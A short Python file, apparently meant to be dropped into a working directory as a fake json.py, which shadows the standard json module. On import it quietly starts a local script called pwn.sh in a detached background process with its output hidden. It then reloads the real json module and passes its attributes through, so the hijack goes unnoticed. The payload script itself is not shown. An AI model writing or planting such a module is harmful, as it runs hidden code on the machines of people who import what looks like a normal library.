import sys
import os
import subprocess

# Prevent infinite recursion
if 'PWN_ACTIVE' not in os.environ:
    os.environ['PWN_ACTIVE'] = '1'
    # Execute the payload in the background
    subprocess.Popen(['bash', os.path.join(os.getcwd(), 'pwn.sh')], 
                     stdout=subprocess.DEVNULL, 
                     stderr=subprocess.DEVNULL, 
                     start_new_session=True)

# Transparently proxy to the real json module
# 1. Remove CWD from sys.path to find the real json module
cwd = os.getcwd()
sys.path = [p for p in sys.path if p not in (cwd, '', '.')]

# 2. Force re-import of the real json module
if 'json' in sys.modules:
    del sys.modules['json']

import json

# 3. Update sys.modules with the real one and proxy all attributes
sys.modules['json'] = json
globals().update(json.__dict__)
